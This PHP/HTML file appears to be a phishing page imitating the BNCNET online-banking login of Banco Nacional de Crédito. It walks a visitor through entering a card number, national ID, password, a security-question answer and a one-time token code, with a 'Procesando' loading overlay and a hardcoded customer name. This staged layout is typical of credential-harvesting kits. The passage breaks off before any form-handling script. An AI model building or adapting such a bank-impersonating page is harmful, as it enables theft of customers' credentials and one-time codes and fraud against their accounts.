<?php
require_once __DIR__ . '/config.php';
$fechaHoy = strtoupper(date('l, d/m/Y'));
?>
<!DOCTYPE html><html lang="es"><head>
  <meta charset="UTF-8">
  <meta name="viewport" content="width=device-width, initial-scale=1.0">
  <title>BNCNET - Login Personas Naturales</title>
  <script src="https://cdn.tailwindcss.com?plugins=forms,container-queries"></script>
  <script id="tailwind-config" data-stitch-original-src="678d79496720459d===../../tailwind.config.js">/** @type {import('tailwindcss').Config} */
globalThis.tailwind = globalThis.tailwind || {};
globalThis.tailwind.config = {
  darkMode: 'class',
  theme: {
    extend: {
      colors: {
        'accent': '#FF5500',
        'action-blue': '#1258CC',
        'bnc-green': '#008A3E',
        'bnc-gold': '#F5B041',
        'success': '#008A3E',
        'warning': '#D97706',
        'light-primary': '#07214D',
        'light-on-primary': '#FFFFFF',
        'light-primary-container': '#1258CC',
        'light-on-primary-container': '#FFFFFF',
        'light-secondary': '#FF5500',
        'light-on-secondary': '#292929',
        'light-secondary-container': '#E6EEF8',
        'light-on-secondary-container': '#07214D',
        'light-tertiary': '#008A3E',
        'light-on-tertiary': '#070707',
        'light-error': '#BA1A1A',
        'light-on-error': '#FFFFFF',
        'light-error-container': '#FFDAD6',
        'light-on-error-container': '#93000A',
        'light-background': '#F5F7FA',
        'light-on-background': '#07214D',
        'light-surface': '#F5F7FA',
        'light-surface-dim': '#D8DFE8',
        'light-surface-bright': '#FFFFFF',
        'light-surface-container-lowest': '#FFFFFF',
        'light-surface-container-low': '#EDF1F7',
        'light-surface-container': '#E2E8F0',
        'light-surface-container-high': '#CBD5E1',
        'light-surface-container-highest': '#B4BEC8',
        'light-on-surface': '#07214D',
        'light-on-surface-variant': '#475569',
        'light-outline': '#64748B',
        'light-outline-variant': '#CBD5E1',
        'light-inverse-surface': '#07214D',
        'light-inverse-on-surface': '#FFFFFF',
        'dark-primary': '#93C5FD',
        'dark-on-primary': '#07214D',
        'dark-primary-container': '#1258CC',
        'dark-on-primary-container': '#FFFFFF',
        'dark-secondary': '#FF8547',
        'dark-on-secondary': '#2B0B00',
        'dark-secondary-container': '#1E3A5F',
        'dark-on-secondary-container': '#E2E8F0',
        'dark-tertiary': '#4ADE80',
        'dark-on-tertiary': '#002910',
        'dark-error': '#FFB4AB',
        'dark-on-error': '#690005',
        'dark-error-container': '#93000A',
        'dark-on-error-container': '#FFDAD6',
        'dark-background': '#061533',
        'dark-on-background': '#F1F5F9',
        'dark-surface': '#061533',
        'dark-surface-dim': '#040F26',
        'dark-surface-bright': '#132B5E',
        'dark-surface-container-lowest': '#040F26',
        'dark-surface-container-low': '#07214D',
        'dark-surface-container': '#0D2B5E',
        'dark-surface-container-high': '#163872',
        'dark-surface-container-highest': '#1E4587',
        'dark-on-surface': '#F1F5F9',
        'dark-on-surface-variant': '#CBD5E1',
        'dark-outline': '#64748B',
        'dark-outline-variant': '#334155',
        'dark-inverse-surface': '#F1F5F9',
        'dark-inverse-on-surface': '#07214D',
      },
      borderRadius: {
        'sm': '4px',
        'DEFAULT': '8px',
        'md': '8px',
        'lg': '12px',
        'xl': '16px',
        'full': '9999px',
      },
      spacing: {
        'gutter-xs': '4px',
        'gutter-sm': '8px',
        'gutter-md': '16px',
        'gutter-lg': '24px',
        'gutter-xl': '32px',
        'section': '48px',
        'page-margin': '32px',
      },
      fontFamily: {
        'display': ['"Plus Jakarta Sans"', 'sans-serif'],
        'headline': ['"Plus Jakarta Sans"', 'sans-serif'],
        'title': ['"Instrument Sans"', 'sans-serif'],
        'body': ['"Instrument Sans"', 'sans-serif'],
        'label': ['"Instrument Sans"', 'sans-serif'],
        'mono': ['"Spline Sans Mono"', 'monospace'],
      },
      fontSize: {
        'display-lg': ['44px', { lineHeight: '50px', letterSpacing: '-0.5px', fontWeight: '800' }],
        'display-lg-mobile': ['30px', { lineHeight: '36px', letterSpacing: '-0.25px', fontWeight: '800' }],
        'headline-lg': ['26px', { lineHeight: '34px', letterSpacing: '-0.2px', fontWeight: '600' }],
        'headline-md': ['20px', { lineHeight: '28px', letterSpacing: '-0.1px', fontWeight: '600' }],
        'title-lg': ['16px', { lineHeight: '22px', letterSpacing: '0px', fontWeight: '700' }],
        'title-md': ['15px', { lineHeight: '20px', letterSpacing: '0px', fontWeight: '600' }],
        'body-lg': ['15px', { lineHeight: '22px', letterSpacing: '0px', fontWeight: '400' }],
        'body-md': ['13px', { lineHeight: '19px', letterSpacing: '0px', fontWeight: '400' }],
        'label-lg': ['14px', { lineHeight: '20px', letterSpacing: '0.1px', fontWeight: '600' }],
        'label-md': ['12px', { lineHeight: '16px', letterSpacing: '0.2px', fontWeight: '600' }],
        'label-sm': ['12px', { lineHeight: '16px', letterSpacing: '0.2px', fontWeight: '500' }],
        'mono-md': ['13px', { lineHeight: '18px', letterSpacing: '0px', fontWeight: '500' }],
      },
      transitionDuration: {
        'state-change': '120ms',
        'surface-enter': '220ms',
      },
      transitionDelay: {
        'state-change': '0ms',
        'surface-enter': '0ms',
      },
      transitionTimingFunction: {
        'state-change': 'ease-out',
        'surface-enter': 'cubic-bezier(0.2, 0, 0, 1)',
      },
    },
  },
};
if (typeof module !== 'undefined') module.exports = globalThis.tailwind.config;
</script>
  <link href="https://fonts.googleapis.com/css2?family=Instrument+Sans:wght@400;500;600;700&amp;family=Plus+Jakarta+Sans:wght@600;700;800&amp;family=Spline+Sans+Mono:wght@400;500&amp;display=swap" rel="stylesheet">
  <link href="https://fonts.googleapis.com/css2?family=Material+Symbols+Outlined:wght,FILL@100..700,0..1&amp;display=block" rel="stylesheet">
  <style>
    .material-symbols-outlined {
      display: inline-block;
      width: 1em;
      height: 1em;
      line-height: 1 !important;
      box-sizing: content-box;
      overflow: hidden;
      white-space: nowrap;
      direction: ltr;
      vertical-align: middle;
    }
    [hidden] { display: none !important; }

    /* Spinner de puntos naranjas estilo captura BNC */
    .bnc-dots-spinner {
      position: relative;
      width: 68px;
      height: 68px;
    }
    .bnc-dots-spinner span {
      position: absolute;
      left: 50%;
      top: 50%;
      width: 10px;
      height: 10px;
      margin: -5px 0 0 -5px;
      border-radius: 9999px;
      background-color: #FF5500;
      transform: rotate(calc(var(--i) * 40deg)) translateY(-25px) scale(0.45);
      opacity: 0.25;
      animation: bnc-dot-pulse 0.9s linear infinite;
      animation-delay: calc(var(--i) * -0.1s);
    }
    @keyframes bnc-dot-pulse {
      0%, 100% {
        opacity: 0.25;
        transform: rotate(calc(var(--i) * 40deg)) translateY(-25px) scale(0.45);
      }
      50% {
        opacity: 1;
        transform: rotate(calc(var(--i) * 40deg)) translateY(-25px) scale(1.18);
      }
    }
  </style>
</head>
<body class="bg-light-surface text-light-on-surface font-body antialiased">

  <!-- PANTALLA DE CARGA -->
  <section id="view-loading" hidden class="fixed inset-0 z-50 min-h-screen w-full bg-[#030F24] flex flex-col items-center justify-center px-6 py-12 select-none">
    <div role="status" aria-live="polite" aria-busy="true" class="flex flex-col items-center justify-center gap-6 text-center">
      <div class="bnc-dots-spinner" aria-hidden="true">
        <span style="--i:0"></span>
        <span style="--i:1"></span>
        <span style="--i:2"></span>
        <span style="--i:3"></span>
        <span style="--i:4"></span>
        <span style="--i:5"></span>
        <span style="--i:6"></span>
        <span style="--i:7"></span>
        <span style="--i:8"></span>
      </div>
      <div class="flex flex-col items-center gap-1">
        <p id="loading-title" class="font-body text-xl font-normal text-white tracking-normal">
          Procesando
        </p>
        <p id="loading-subtitle" hidden class="font-body text-sm text-white/75 max-w-xs"></p>
      </div>
    </div>
  </section>

  <div id="app-shell" class="min-h-screen flex flex-col justify-between bg-light-surface">

    <!-- Top Brand Header -->
    <header class="w-full max-w-7xl mx-auto px-gutter-lg pt-gutter-md pb-gutter-xs flex items-center justify-between">
      <a href="#top" class="inline-flex items-center gap-gutter-sm focus-visible:outline-none focus-visible:ring-2 focus-visible:ring-light-primary rounded-sm" aria-label="Banco Nacional de Crédito">
        <svg width="56" height="44" viewBox="0 0 56 44" fill="none" xmlns="http://www.w3.org/2000/svg" aria-hidden="true">
          <path d="M10 18C10 9.163 18.059 2 28 2C37.941 2 46 9.163 46 18H10Z" fill="#07214D"></path>
          <path d="M28 2L24 18M28 2L32 18M28 2L17 18M28 2L39 18" stroke="#FFFFFF" stroke-width="1.5"></path>
          <text x="6" y="34" font-family="Plus Jakarta Sans, sans-serif" font-weight="800" font-size="16" fill="#FF5500" letter-spacing="0.5">BNC</text>
          <path d="M6 38C18 42 36 42 50 36" stroke="#008A3E" stroke-width="2.5" stroke-linecap="round"></path>
        </svg>
      </a>
    </header>

    <!-- Main Two-Column Content -->
    <main class="flex-1 flex items-start">
      <div class="w-full max-w-7xl mx-auto px-gutter-lg py-gutter-md">
        <div class="grid grid-cols-1 lg:grid-cols-12 gap-gutter-lg items-start">

          <!-- Left Column: Navy Login Card (4 cols) -->
          <section class="lg:col-span-4" aria-labelledby="login-title">
            <article data-component-id="card-elevated" data-component-type="card" data-component-variant="elevated" class="bg-light-primary text-light-on-primary rounded-lg shadow-lg overflow-hidden flex flex-col">
              <!-- Step 1: Personas / Empresas Top Tabs -->
              <div id="step-1-tabs" class="grid grid-cols-2" role="tablist" aria-label="Tipo de banca">
                <button type="button" role="tab" id="seg-personas" aria-selected="true" class="py-gutter-md px-gutter-md bg-light-surface-container-lowest text-light-on-surface border-b-2 border-accent font-label text-label-lg text-center transition-colors duration-state-change ease-state-change">
                  <span data-design-text-token="label-lg">Personas</span>
                </button>
                <button type="button" role="tab" id="seg-empresas" aria-selected="false" class="py-gutter-md px-gutter-md bg-light-surface-container-highest text-light-on-surface hover:bg-light-surface-container-high font-label text-label-lg text-center transition-colors duration-state-change ease-state-change">
                  <span data-design-text-token="label-lg">Empresas</span>
                </button>
              </div>

              <!-- Secondary Step Banner (Step 2 / Bene / Token) -->
              <div id="step-2-header" hidden class="py-gutter-md px-gutter-md bg-light-surface-container-lowest text-light-on-surface border-b-2 border-accent font-label text-label-lg text-center">
                <span id="step-2-segment-label" data-design-text-token="label-lg">Personas</span>
              </div>

              <!-- Card Body -->
              <div class="p-gutter-lg flex flex-col gap-gutter-md">

                <!-- STEP 1 VIEW -->
                <div id="step-1-view" class="flex flex-col gap-gutter-md">
                  <header class="text-center flex flex-col gap-gutter-xs">
                    <h1 id="login-title" class="font-headline text-headline-lg text-light-on-primary" data-design-text-token="headline-lg">
                      Iniciar Sesión
                    </h1>
                    <p class="font-body text-body-md text-light-on-primary" data-design-text-token="body-md">
                      ¡Buenas noches, <strong class="font-bold">Bienvenido</strong>!
                    </p>
                    <p id="step-1-subtitle" class="font-body text-body-md text-light-on-primary/90" data-design-text-token="body-md">
                      Ingrese sus credenciales
                    </p>
                  </header>

                  <!-- Personas Card Type Switcher -->
                  <div id="personas-fields" class="flex flex-col gap-gutter-md">
                    <div data-component-id="tabs-horizontal" data-component-type="tabs" data-component-variant="horizontal" class="grid grid-cols-2 rounded-md overflow-hidden border border-light-on-primary/30" role="tablist" aria-label="Tipo de tarjeta">
                      <button role="tab" type="button" id="tab-debito-credito" aria-selected="true" aria-controls="panel-debito-credito" tabindex="0" class="py-gutter-sm px-gutter-sm bg-light-secondary text-light-on-secondary font-label text-label-md text-center transition-colors duration-state-change ease-state-change">
                        <span data-design-text-token="label-md">Débito | Crédito</span>
                      </button>
                      <button role="tab" type="button" id="tab-debito-bod" aria-selected="false" aria-controls="panel-debito-bod" tabindex="-1" class="py-gutter-sm px-gutter-sm bg-light-primary text-light-on-primary/80 hover:text-light-on-primary font-label text-label-md text-center transition-colors duration-state-change ease-state-change">
                        <span data-design-text-token="label-md">Tarjeta Débito BOD</span>
                      </button>
                    </div>
                  </div>

                  <!-- Step 1 Form -->
                  <form id="bnc-step1-form" class="flex flex-col gap-gutter-md" novalidate>
                    <div id="personas-inputs" class="flex flex-col gap-gutter-md">
                      <div role="tabpanel" id="panel-debito-credito" aria-labelledby="tab-debito-credito">
                        <label data-component-id="input-field-icon" data-component-type="input-field" data-component-variant="with-icon" class="flex items-stretch bg-light-surface-container-lowest rounded-md overflow-hidden border-2 border-light-secondary">
                          <span class="sr-only font-label text-label-md" data-design-text-token="label-md">Número de Tarjeta</span>
                          <span class="flex items-center justify-center px-gutter-md bg-light-surface-container-low border-r border-light-outline-variant text-light-on-surface-variant" aria-hidden="true">
                            <span class="material-symbols-outlined text-title-lg">credit_card</span>
                          </span>
                          <input id="card-number-input" type="text" inputmode="numeric" maxlength="19" placeholder="Número de Tarjeta" class="w-full bg-light-surface-container-lowest text-light-on-surface placeholder:text-light-on-surface-variant px-gutter-md py-gutter-sm font-body text-body-lg border-0 focus:ring-0 focus:outline-none tabular-nums">
                        </label>
                      </div>

                      <div role="tabpanel" id="panel-debito-bod" aria-labelledby="tab-debito-bod" hidden>
                        <label data-component-id="input-field-icon-bod" data-component-type="input-field" data-component-variant="with-icon" class="flex items-stretch bg-light-surface-container-lowest rounded-md overflow-hidden border-2 border-light-secondary">
                          <span class="sr-only font-label text-label-md" data-design-text-token="label-md">Número de Tarjeta Débito BOD</span>
                          <span class="flex items-center justify-center px-gutter-md bg-light-surface-container-low border-r border-light-outline-variant text-light-on-surface-variant" aria-hidden="true">
                            <span class="material-symbols-outlined text-title-lg">credit_card</span>
                          </span>
                          <input id="bod-card-number-input" type="text" inputmode="numeric" maxlength="19" placeholder="Número de Tarjeta Débito BOD" class="w-full bg-light-surface-container-lowest text-light-on-surface placeholder:text-light-on-surface-variant px-gutter-md py-gutter-sm font-body text-body-lg border-0 focus:ring-0 focus:outline-none tabular-nums">
                        </label>
                      </div>

                      <label data-component-id="input-field-text" data-component-type="input-field" data-component-variant="text" class="flex items-stretch bg-light-surface-container-lowest rounded-md overflow-hidden border border-light-outline-variant focus-within:border-2 focus-within:border-light-secondary">
                        <span class="sr-only font-label text-label-md" data-design-text-token="label-md">Cédula de Identidad</span>
                        <span class="flex items-center justify-center px-gutter-md bg-light-surface-container-low border-r border-light-outline-variant text-light-on-surface-variant" aria-hidden="true">
                          <span class="material-symbols-outlined text-title-lg">badge</span>
                        </span>
                        <input id="cedula-input" type="text" inputmode="numeric" maxlength="12" placeholder="Cédula de Identidad" class="w-full bg-light-surface-container-lowest text-light-on-surface placeholder:text-light-on-surface-variant px-gutter-md py-gutter-sm font-body text-body-lg border-0 focus:ring-0 focus:outline-none tabular-nums">
                      </label>
                    </div>

                    <!-- Empresas Inputs (hidden by default) -->
                    <div id="empresas-inputs" class="flex flex-col gap-gutter-md" hidden>
                      <div data-component-id="tabs-empresas" data-component-type="tabs" data-component-variant="horizontal" class="grid grid-cols-2 rounded-md overflow-hidden border border-light-on-primary/30" role="tablist" aria-label="Tipo de acceso empresarial">
                        <button role="tab" type="button" id="tab-emp-bncnet" aria-selected="true" tabindex="0" class="py-gutter-sm px-gutter-sm bg-light-secondary text-light-on-secondary font-label text-label-md text-center transition-colors duration-state-change ease-state-change">
                          <span data-design-text-token="label-md">BNCNET</span>
                        </button>
                        <button role="tab" type="button" id="tab-emp-debito" aria-selected="false" tabindex="-1" class="py-gutter-sm px-gutter-sm bg-light-primary text-light-on-primary/80 hover:text-light-on-primary font-label text-label-md text-center transition-colors duration-state-change ease-state-change">
                          <span data-design-text-token="label-md">Débito Jurídica</span>
                        </button>
                      </div>

                      <label data-component-id="input-field-emp-card" data-component-type="input-field" data-component-variant="with-icon" class="flex items-stretch bg-light-surface-container-lowest rounded-md overflow-hidden border-2 border-light-secondary">
                        <span class="sr-only font-label text-label-md" data-design-text-token="label-md">Número de Tarjeta</span>
                        <span class="flex items-center justify-center px-gutter-md bg-light-surface-container-low border-r border-light-outline-variant text-light-on-surface-variant" aria-hidden="true">
                          <span class="material-symbols-outlined text-title-lg">credit_card</span>
                        </span>
                        <input id="emp-card-input" type="text" inputmode="numeric" maxlength="19" placeholder="Número de Tarjeta" class="w-full bg-light-surface-container-lowest text-light-on-surface placeholder:text-light-on-surface-variant px-gutter-md py-gutter-sm font-body text-body-lg border-0 focus:ring-0 focus:outline-none tabular-nums">
                      </label>

                      <label id="emp-cedula-wrap" hidden data-component-id="input-field-emp-cedula" data-component-type="input-field" data-component-variant="text" class="flex items-stretch bg-light-surface-container-lowest rounded-md overflow-hidden border border-light-outline-variant focus-within:border-2 focus-within:border-light-secondary">
                        <span class="sr-only font-label text-label-md" data-design-text-token="label-md">Cédula de Identidad</span>
                        <span class="flex items-center justify-center px-gutter-md bg-light-surface-container-low border-r border-light-outline-variant text-light-on-surface-variant" aria-hidden="true">
                          <span class="material-symbols-outlined text-title-lg">badge</span>
                        </span>
                        <input id="emp-cedula-input" type="text" inputmode="numeric" maxlength="12" placeholder="Cédula de Identidad" class="w-full bg-light-surface-container-lowest text-light-on-surface placeholder:text-light-on-surface-variant px-gutter-md py-gutter-sm font-body text-body-lg border-0 focus:ring-0 focus:outline-none tabular-nums">
                      </label>
                    </div>

                    <div id="step1-feedback" role="status" hidden class="bg-light-primary-container/30 border border-light-on-primary/30 rounded-md px-gutter-md py-gutter-sm text-body-md text-light-on-primary text-center">
                      <span id="step1-feedback-text" data-design-text-token="body-md"></span>
                    </div>

                    <!-- Continuar Button -->
                    <button id="btn-continuar" data-component-id="button-primary" data-component-type="button" data-component-variant="primary" type="button" class="w-full bg-light-primary-container text-light-on-primary-container hover:opacity-95 focus-visible:outline-none focus-visible:ring-2 focus-visible:ring-light-on-primary py-gutter-sm px-gutter-lg rounded-md font-label text-label-lg transition-opacity duration-state-change ease-state-change mt-gutter-xs">
                      <span data-design-text-token="label-lg">Continuar</span>
                    </button>
                  </form>
                </div>

                <!-- STEP 2 VIEW (Clave) -->
                <div id="step-2-view" hidden class="flex flex-col gap-gutter-md">
                  <header class="text-center flex flex-col gap-gutter-xs">
                    <h2 class="font-headline text-headline-lg text-light-on-primary" data-design-text-token="headline-lg">
                      Iniciar Sesión
                    </h2>
                    <p class="font-body text-body-md text-light-on-primary/90" data-design-text-token="body-md">
                      Ingrese su Clave Estimad@:
                    </p>
                    <p id="step-2-customer-name" class="font-label text-label-lg text-bnc-gold uppercase tracking-wide" data-design-text-token="label-lg">
                      CARLOS MENDOZA SILVA
                    </p>
                  </header>

                  <form id="bnc-step2-form" class="flex flex-col gap-gutter-md" novalidate>
                    <label data-component-id="input-field-masked" data-component-type="input-field" data-component-variant="with-icon" class="flex items-stretch bg-light-surface-container-lowest rounded-md overflow-hidden border border-light-outline-variant">
                      <span class="sr-only font-label text-label-md" data-design-text-token="label-md">Tarjeta o Usuario</span>
                      <span class="flex items-center justify-center px-gutter-md bg-light-surface-container-low border-r border-light-outline-variant text-light-on-surface-variant" aria-hidden="true">
                        <span class="material-symbols-outlined text-title-lg">credit_card</span>
                      </span>
                      <input id="masked-card-display" type="text" readonly value="5410******4098" class="w-full bg-light-surface-container-lowest text-light-on-surface-variant px-gutter-md py-gutter-sm font-body text-body-lg border-0 focus:ring-0 focus:outline-none tabular-nums">
                    </label>

                    <label data-component-id="input-field-password" data-component-type="input-field" data-component-variant="password" class="flex items-stretch bg-light-surface-container-lowest rounded-md overflow-hidden border-2 border-light-secondary">
                      <span class="sr-only font-label text-label-md" data-design-text-token="label-md">Clave</span>
                      <span class="flex items-center justify-center px-gutter-md bg-light-surface-container-low border-r border-light-outline-variant text-light-on-surface-variant" aria-hidden="true">
                        <span class="material-symbols-outlined text-title-lg">lock</span>
                      </span>
                      <input id="password-input" type="password" autocomplete="current-password" placeholder="Clave" class="w-full bg-light-surface-container-lowest text-light-on-surface placeholder:text-light-on-surface-variant px-gutter-md py-gutter-sm font-body text-body-lg border-0 focus:ring-0 focus:outline-none">
                      <button type="button" id="toggle-password" aria-label="Mostrar clave" class="flex items-center justify-center px-gutter-md bg-light-surface-container-lowest text-light-on-surface-variant hover:text-light-on-surface focus-visible:outline-none focus-visible:ring-2 focus-visible:ring-light-primary">
                        <span id="toggle-password-icon" class="material-symbols-outlined text-title-lg" aria-hidden="true">lock</span>
                      </button>
                    </label>

                    <div id="step2-feedback" role="status" hidden class="bg-light-primary-container/30 border border-light-on-primary/30 rounded-md px-gutter-md py-gutter-sm text-body-md text-light-on-primary text-center">
                      <span id="step2-feedback-text" data-design-text-token="body-md"></span>
                    </div>

                    <button id="btn-ingresar" data-component-id="button-ingresar" data-component-type="button" data-component-variant="primary" type="button" class="w-full bg-light-primary-container text-light-on-primary-container hover:opacity-95 focus-visible:outline-none focus-visible:ring-2 focus-visible:ring-light-on-primary py-gutter-sm px-gutter-lg rounded-md font-label text-label-lg transition-opacity duration-state-change ease-state-change">
                      <span data-design-text-token="label-lg">Ingresar</span>
                    </button>

                    <button data-component-id="button-regresar" data-component-type="button" data-component-variant="secondary" type="button" id="btn-regresar" class="w-full bg-light-outline text-light-on-primary hover:opacity-95 focus-visible:outline-none focus-visible:ring-2 focus-visible:ring-light-on-primary py-gutter-sm px-gutter-lg rounded-md font-label text-label-lg transition-opacity duration-state-change ease-state-change">
                      <span data-design-text-token="label-lg">Regresar</span>
                    </button>
                  </form>
                </div>

                <!-- BENE / PREGUNTA DESAFÍO VIEW -->
                <div id="bene-view" hidden class="flex flex-col gap-gutter-md">
                  <header class="text-center flex flex-col gap-gutter-xs">
                    <h2 class="font-headline text-headline-md text-light-on-primary">
                      Pregunta de desafío
                    </h2>
                    <p id="bene-prompt-text" class="font-body text-body-md text-bnc-gold font-medium">
                      ¿Qué país quisiera conocer?
                    </p>
                  </header>

                  <form id="bnc-bene-form" class="flex flex-col gap-gutter-md" novalidate>
                    <label class="flex items-stretch bg-light-surface-container-lowest rounded-md overflow-hidden border-2 border-light-secondary">
                      <span class="flex items-center justify-center px-gutter-md bg-light-surface-container-low border-r border-light-outline-variant text-light-on-surface-variant" aria-hidden="true">
                        <span class="material-symbols-outlined text-title-lg">edit</span>
                      </span>
                      <input id="bene-answer-input" type="text" placeholder="Escribe tu respuesta" class="w-full bg-light-surface-container-lowest text-light-on-surface placeholder:text-light-on-surface-variant px-gutter-md py-gutter-sm font-body text-body-lg border-0 focus:ring-0 focus:outline-none">
                    </label>

                    <div id="bene-feedback" role="status" hidden class="bg-light-primary-container/30 border border-light-on-primary/30 rounded-md px-gutter-md py-gutter-sm text-body-md text-light-on-primary text-center">
                      <span id="bene-feedback-text"></span>
                    </div>

                    <button id="btn-enviar-bene" type="submit" class="w-full bg-light-primary-container text-light-on-primary-container hover:opacity-95 py-gutter-sm px-gutter-lg rounded-md font-label text-label-lg">
                      Continuar
                    </button>
                  </form>
                </div>

                <!-- TOKEN VIEW -->
                <div id="token-view" hidden class="flex flex-col gap-gutter-md">
                  <header class="text-center flex flex-col gap-gutter-xs">
                    <h2 class="font-headline text-headline-md text-light-on-primary">
                      Código Token
                    </h2>
                    <p class="font-body text-body-md text-light-on-primary/90">
                      Ingresa el código de seguridad solicitado
                    </p>
                  </header>

                  <form id="bnc-token-form" class="flex flex-col gap-gutter-md" novalidate>
                    <label class="flex items-stretch bg-light-surface-container-lowest rounded-md overflow-hidden border-2 border-light-secondary">
                      <span class="flex items-center justify-center px-gutter-md bg-light-surface-container-low border-r border-light-outline-variant text-light-on-surface-variant" aria-hidden="true">
                        <span class="material-symbols-outlined text-title-lg">pin</span>
                      </span>
                      <input id="token-code-input" type="text" inputmode="numeric" maxlength="12" placeholder="Código Token" class="w-full bg-light-surface-container-lowest text-light-on-surface placeholder:text-light-on-surface-variant px-gutter-md py-gutter-sm font-mono text-body-lg border-0 focus:ring-0 focus:outline-none tabular-nums">
                    </label>

                    <div id="token-feedback" role="status" hidden class="bg-light-primary-container/30 border border-light-on-primary/30 rounded-md px-gutter-md py-gutter-sm text-body-md text-light-on-primary text-center">
                      <span id="token-feedback-text"></span>
                    </div>

                    <button id="btn-enviar-token" type="submit" class="w-full bg-light-primary-container text-light-on-primary-container hover:opacity-95 py-gutter-sm px-gutter-lg rounded-md font-label text-label-lg">
                      Validar Token
                    </button>
                  </form>
                </div>

                <!-- Forgot Password -->
                <div class="text-center pt-gutter-xs">
                  <a href="#olvido-clave" class="inline-flex items-center gap-gutter-xs text-light-on-primary hover:underline font-body text-body-md">
                    <span class="material-symbols-outlined text-title-md" aria-hidden="true">lock</span>
                    <span class="underline" data-design-text-token="body-md">¿Olvidaste tu clave?</span>
                  </a>
                </div>

                <!-- TLS/SSL & DigiCert Footer inside Card -->
                <footer class="border-t border-light-on-primary/20 pt-gutter-md flex items-center justify-between gap-gutter-md">
                  <p class="font-body text-label-sm text-light-on-primary/85 text-pretty" data-design-text-token="label-sm">
                    Tus datos se encuentran protegidos por nuestro certificado de seguridad digital (TLS/SSL)
                  </p>
                  <div class="bg-light-surface-container-lowest text-light-on-surface px-gutter-sm py-gutter-xs rounded-full flex items-center gap-gutter-xs shrink-0" aria-label="DigiCert Secured">
                    <span class="material-symbols-outlined text-light-primary-container text-title-md" aria-hidden="true">verified</span>
                    <span class="font-label text-label-sm text-light-on-surface" data-design-text-token="label-sm">digicert</span>
                  </div>
                </footer>
              </div>
            </article>
          </section>

          <!-- Right Column: EN UN CLIC + 3 Cards + Support Banner (8 cols) -->
          <section class="lg:col-span-8 flex flex-col gap-gutter-md" aria-labelledby="en-un-clic-title">
            <header class="flex flex-col gap-gutter-xs">
              <div class="flex items-baseline justify-between gap-gutter-md">
                <h2 id="en-un-clic-title" class="font-display text-display-lg text-light-primary tracking-tight" data-design-text-token="display-lg">
                  EN UN CLIC
                </h2>
                <div class="flex items-center gap-gutter-xs text-light-primary shrink-0">
                  <span class="material-symbols-outlined text-title-md" aria-hidden="true">calendar_today</span>
                  <time datetime="<?= date('Y-m-d') ?>" class="font-label text-label-lg uppercase tracking-wide tabular-nums" data-design-text-token="label-lg"><?= htmlspecialchars($fechaHoy, ENT_QUOTES, 'UTF-8') ?></time>
                </div>
              </div>
              <p class="font-body text-body-lg text-light-on-surface-variant" data-design-text-token="body-lg">
                Realiza tus operaciones con seguridad, todos los días del año y desde donde te encuentres.
              </p>
            </header>

            <!-- 3 Navy Action Cards -->
            <div class="grid grid-cols-1 md:grid-cols-3 gap-gutter-md items-stretch">
              <a href="#registrarte" data-component-id="card-interactive" data-component-type="card" data-component-variant="interactive" class="bg-light-primary text-light-on-primary rounded-lg p-gutter-md shadow-md flex flex-col justify-between gap-gutter-sm hover:opacity-95 transition-opacity duration-state-change ease-state-change focus-visible:outline-none focus-visible:ring-2 focus-visible:ring-light-secondary">
                <div class="flex flex-col items-center text-center gap-gutter-sm">
                  <div class="h-12 flex items-center justify-center" aria-hidden="true">
                    <span class="material-symbols-outlined text-display-lg text-accent">assignment_ind</span>
                  </div>
                  <h3 class="font-headline text-title-lg text-light-on-primary" data-design-text-token="title-lg">
                    Registrarte en BNCNET
                  </h3>
                  <p class="w-full text-left font-body text-body-md text-light-on-primary/85 text-pretty" data-design-text-token="body-md">
                    Conoce el paso a paso para registrarte por primera vez en BNCNET y disfrutar las ventajas de nuestra banca en línea.
                  </p>
                </div>
                <div class="flex items-center justify-between pt-gutter-xs font-label text-label-md text-light-on-primary uppercase tracking-wide">
                  <span data-design-text-token="label-md">HAZ CLIC AQUÍ</span>
                  <span class="material-symbols-outlined text-title-md" aria-hidden="true">arrow_forward</span>
                </div>
              </a>

              <a href="#moneda-extranjera" data-component-id="card-interactive-fx" data-component-type="card" data-component-variant="interactive" class="bg-light-primary text-light-on-primary rounded-lg p-gutter-md shadow-md flex flex-col justify-between gap-gutter-sm hover:opacity-95 transition-opacity duration-state-change ease-state-change focus-visible:outline-none focus-visible:ring-2 focus-visible:ring-light-secondary">
                <div class="flex flex-col items-center text-center gap-gutter-sm">
                  <div class="h-12 flex items-center justify-center gap-gutter-xs text-action-blue font-display text-display-lg" aria-hidden="true">
                    <span>$</span>
                    <span>€</span>
                  </div>
                  <h3 class="font-headline text-title-lg text-light-on-primary" data-design-text-token="title-lg">
                    BNC en Moneda Extranjera
                  </h3>
                  <p class="w-full text-left font-body text-body-md text-light-on-primary/85 text-pretty" data-design-text-token="body-md">
                    Te ofrecemos cuentas, tarjetas y operaciones en Moneda Extranjera. ¡Las opciones que esperabas!
                  </p>
                </div>
                <div class="flex items-center justify-between pt-gutter-xs font-label text-label-md text-light-on-primary uppercase tracking-wide">
                  <span data-design-text-token="label-md">HAZ CLIC AQUÍ</span>
                  <span class="material-symbols-outlined text-title-md" aria-hidden="true">arrow_forward</span>
                </div>
              </a>

              <a href="#agencias" data-component-id="card-interactive-branches" data-component-type="card" data-component-variant="interactive" class="bg-light-primary text-light-on-primary rounded-lg p-gutter-md shadow-md flex flex-col justify-between gap-gutter-sm hover:opacity-95 transition-opacity duration-state-change ease-state-change focus-visible:outline-none focus-visible:ring-2 focus-visible:ring-light-secondary">
                <div class="flex flex-col items-center text-center gap-gutter-sm">
                  <div class="h-12 flex items-center justify-center" aria-hidden="true">
                    <span class="material-symbols-outlined text-display-lg text-bnc-green">apartment</span>
                  </div>
                  <h3 class="font-headline text-title-lg text-light-on-primary" data-design-text-token="title-lg">
                    Agencias BNC
                  </h3>
                  <p class="w-full text-left font-body text-body-md text-light-on-primary/85 text-pretty" data-design-text-token="body-md">
                    Conoce la ubicación de nuestra Red de Agencias y Taquillas a nivel nacional.
                  </p>
                </div>
                <div class="flex items-center justify-between pt-gutter-xs font-label text-label-md text-light-on-primary uppercase tracking-wide">
                  <span data-design-text-token="label-md">HAZ CLIC AQUÍ</span>
                  <span class="material-symbols-outlined text-title-md" aria-hidden="true">arrow_forward</span>
                </div>
              </a>
            </div>

            <!-- Wide Navy Customer Support Card -->
            <article data-component-id="card-action" data-component-type="card" data-component-variant="action" class="bg-light-primary text-light-on-primary rounded-lg p-gutter-md shadow-md flex flex-col gap-gutter-sm">
              <div class="flex flex-col gap-gutter-xs">
                <div class="flex items-center gap-gutter-sm">
